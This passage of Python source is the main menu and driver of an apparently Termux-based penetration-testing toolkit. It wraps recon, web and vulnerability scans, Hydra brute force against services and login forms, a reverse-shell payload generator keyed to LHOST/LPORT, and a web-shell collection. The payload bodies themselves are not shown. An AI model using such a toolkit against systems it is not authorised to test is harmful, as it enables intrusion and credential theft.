    if result.stderr:
        console.print(Panel(result.stderr[:4000], title="[dim]Stderr[/]", style="dim"))


def pick_action_from(module_name: str, actions: dict) -> Optional[str]:
    console.print(f"\n[bold cyan]== {module_name} ==[/]")
    for key, (label, _) in actions.items():
        console.print(f"  [bold]{key:>2}[/]  {label}")
    console.print("   [bold]0[/]  Back")
    choice = Prompt.ask("[cyan]>[/cyan]", default="0").strip()
    return None if choice == "0" else (choice if choice in actions else None)


def get_target() -> str:
    if SESSION.has_target():
        use = Confirm.ask(
            f"[cyan]Use session target[/cyan] [bold green]{SESSION.target}[/bold green]?",
            default=True,
        )
        if use:
            return SESSION.target
    t = Prompt.ask("[cyan]Target (IP, host, or URL)[/cyan]").strip()
    SESSION.set_target(t)
    return t


def show_history():
    if not SESSION.history:
        console.print("[dim]No scans this session.[/dim]")
        return
    table = Table(title="Session History", box=box.SIMPLE)
    table.add_column("#", style="dim", width=4)
    table.add_column("Module", style="cyan", width=14)
    table.add_column("Action")
    table.add_column("Target", style="green")
    table.add_column("Exit", width=6)
    table.add_column("Time", style="dim", width=20)
    for i, h in enumerate(SESSION.history, 1):
        rc = str(h.returncode)
        rc_s = f"[green]{rc}[/]" if h.returncode == 0 else f"[red]{rc}[/]"
        table.add_row(str(i), h.module, h.action, h.target, rc_s, h.timestamp[:19])
    console.print(table)


def check_tools():
    items = [(t, tool_available(t)) for t in TOOL_LIST]
    half = (len(items) + 1) // 2
    table = Table(title="Tool Availability", box=box.SIMPLE, show_header=True)
    table.add_column("Tool", style="cyan", width=14)
    table.add_column("Status", width=10)
    table.add_column("Tool", style="cyan", width=14)
    table.add_column("Status", width=10)
    for i in range(half):
        t1, ok1 = items[i]
        s1 = "[green]✓[/]" if ok1 else "[red]✗[/]"
        if i + half < len(items):
            t2, ok2 = items[i + half]
            s2 = "[green]✓[/]" if ok2 else "[red]✗[/]"
        else:
            t2, s2 = "", ""
        table.add_row(t1, s1, t2, s2)
    console.print(table)


# ═══════════════════════════════════════════════════════════════
#  MAIN MENU
# ═══════════════════════════════════════════════════════════════
MAIN_MENU = {
    "1": "Recon",
    "2": "Web",
    "3": "Vuln Scan",
    "4": "Creds",
    "5": "Exploit / Post",
    "6": "Network Utils",
    "7": "Report",
    "8": "History",
    "T": "Set / change target",
    "0": "Exit",
}


def main_loop():
    console.print(Text(BANNER, style="bold cyan"))
    target_line = (
        f"[bold green]Target: {SESSION.target}[/]"
        if SESSION.has_target()
        else "[dim]No target set — press T[/dim]"
    )
    console.print(Panel(
        f"[bold white]Amka Pentest Toolkit v{VERSION}[/] — [dim]zero to hero[/dim]\n{target_line}",
        style="cyan", box=box.DOUBLE_EDGE,
    ))
    check_tools()

    while True:
        console.print(f"\n[bold cyan]== Main Menu ==[/]")
        if SESSION.has_target():
            console.print(f"  [dim]Target: [bold green]{SESSION.target}[/bold green][/dim]")
        for k, v in MAIN_MENU.items():
            console.print(f"  [bold]{k:>2}[/]  {v}")

        choice = Prompt.ask("[cyan]>[/cyan]", default="0").strip().upper()

        # ── Exit ──
        if choice == "0":
            console.print("[cyan]Goodbye.[/]")
            break

        # ── Set target ──
        if choice == "T":
            new_t = Prompt.ask("[cyan]New target[/cyan]").strip()
            if new_t:
                SESSION.set_target(new_t)
                console.print(f"[green]Target → {SESSION.target}[/]")
            continue

        # ── History ──
        if choice == "8":
            show_history()
            continue

        # ── Report ──
        if choice == "7":
            target = get_target()
            console.print("\n[bold cyan]== Report ==[/]")
            console.print("  [bold]1[/]  Generate HTML report for current target")
            console.print("  [bold]2[/]  Show session history")
            console.print("  [bold]0[/]  Back")
            rc = Prompt.ask("[cyan]>[/cyan]", default="0").strip()
            if rc == "1":
                path = build_html_report(target)
                if path:
                    console.print(f"[green]Report → {path}[/green]")
                    console.print(f"[dim]View: termux-open {path}[/dim]")
                else:
                    console.print("[yellow]No scan data found for this target.[/yellow]")
            elif rc == "2":
                show_history()
            continue

        # ── Recon ──
        if choice == "1":
            target = get_target()
            ak = pick_action_from("Recon", RECON_ACTIONS)
            if ak is None:
                continue
            label, fn = RECON_ACTIONS[ak]
            console.print(f"[dim]Running: {label} → {target}...[/dim]")
            result = fn(target)
            display_result(result)
            save_report(target, f"recon_{ak}", result.command, result, "info")
            SESSION.record("Recon", label, target, result.returncode)
            continue

        # ── Web ──
        if choice == "2":
            target = get_target()
            ak = pick_action_from("Web", WEB_ACTIONS)
            if ak is None:
                continue
            label, fn = WEB_ACTIONS[ak]
            console.print(f"[dim]Running: {label} → {target}...[/dim]")
            result = fn(target)
            display_result(result)
            save_report(target, f"web_{ak}", result.command, result, "medium")
            SESSION.record("Web", label, target, result.returncode)
            continue

        # ── Vuln Scan ──
        if choice == "3":
            target = get_target()
            ak = pick_action_from("Vuln Scan", VULN_ACTIONS)
            if ak is None:
                continue
            label, fn = VULN_ACTIONS[ak]
            console.print(f"[dim]Running: {label} → {target}...[/dim]")
            result = fn(target)
            display_result(result)
            save_report(target, f"vuln_{ak}", result.command, result, "high")
            SESSION.record("Vuln", label, target, result.returncode)
            continue

        # ── Creds ──
        if choice == "4":
            target = get_target()
            console.print("\n[bold cyan]== Creds — Brute Force ==[/]")
            for k, svc in CREDS_SERVICES.items():
                console.print(f"  [bold]{k}[/]  Hydra {svc.upper()}")
            console.print("  [bold]10[/]  Hydra HTTP POST form")
            console.print("   [bold]0[/]  Back")
            ck = Prompt.ask("[cyan]>[/cyan]", default="0").strip()
            if ck == "0":
                continue
            ul = Prompt.ask("[cyan]Username list[/cyan]").strip()
            pl = Prompt.ask("[cyan]Password list[/cyan]").strip()
            if ck in CREDS_SERVICES:
                svc = CREDS_SERVICES[ck]
                result = creds_hydra(target, svc, ul, pl)
                lbl = f"hydra_{svc}"
            elif ck == "10":
                fp   = Prompt.ask("[cyan]Form path (e.g. /login)[/cyan]").strip()
                fpar = Prompt.ask("[cyan]POST params (user=^USER^&pass=^PASS^)[/cyan]").strip()
                fail = Prompt.ask("[cyan]Failure string[/cyan]").strip()
                result = creds_hydra(
                    _url(target), "http-post-form", ul, pl,
                    extra=[f"{fp}:{fpar}:F={fail}"]
                )
                lbl = "hydra_http_post"
            else:
                console.print("[red]Invalid.[/]")
                continue
            display_result(result)
            save_report(target, lbl, result.command, result, "high")
            SESSION.record("Creds", lbl, target, result.returncode)
            continue

        # ── Exploit / Post ──
        if choice == "5":
            target = get_target()
            console.print("\n[bold cyan]== Exploit / Post ==[/]")
            console.print("  [bold]1[/]  Reverse shell payload generator")
            console.print("  [bold]2[/]  Web shell collection")
            console.print("  [bold]3[/]  Linux privilege escalation checklist")
            console.print("  [bold]4[/]  Windows privilege escalation checklist")
            console.print("  [bold]0[/]  Back")
            ec = Prompt.ask("[cyan]>[/cyan]", default="0").strip()
            if ec == "0":
                continue
            if ec == "1":
                lhost = Prompt.ask("[cyan]LHOST (your IP)[/cyan]").strip()
                lport = Prompt.ask("[cyan]LPORT[/cyan]", default="4444").strip()
                out = build_payloads(lhost, lport)
                console.print(Panel(out, title="[bold red]Reverse Shell Payloads[/]", style="red"))
                out_file = REPORTS_DIR / f"payloads_{lhost}_{lport}.txt"
                REPORTS_DIR.mkdir(parents=True, exist_ok=True)
                out_file.write_text(out)
                console.print(f"[dim]Saved → {out_file}[/dim]")
            elif ec == "2":
                out = build_webshells()
                console.print(Panel(out, title="[bold red]Web Shells[/]", style="red"))
                out_file = REPORTS_DIR / "webshells.txt"
                REPORTS_DIR.mkdir(parents=True, exist_ok=True)
                out_file.write_text(out)
                console.print(f"[dim]Saved → {out_file}[/dim]")
            elif ec == "3":
                console.print(Panel(PRIVESC_LINUX, title="[bold yellow]Linux PrivEsc[/]", style="yellow"))
            elif ec == "4":
                console.print(Panel(PRIVESC_WINDOWS, title="[bold yellow]Windows PrivEsc[/]", style="yellow"))
            continue

        # ── Network Utils ──
        if choice == "6":
            target = get_target()
            ak = pick_action_from("Network Utils", NET_ACTIONS)
            if ak is None:
                continue
            label, fn = NET_ACTIONS[ak]
            console.print(f"[dim]Running: {label} → {target}...[/dim]")
            result = fn(target)
            display_result(result)
            save_report(target, f"net_{ak}", result.command, result, "info")
            SESSION.record("Net", label, target, result.returncode)
            continue

        console.print("[red]Invalid choice.[/]")


# ═══════════════════════════════════════════════════════════════
#  ENTRY POINT
# ═══════════════════════════════════════════════════════════════
if __name__ == "__main__":
    main_loop()
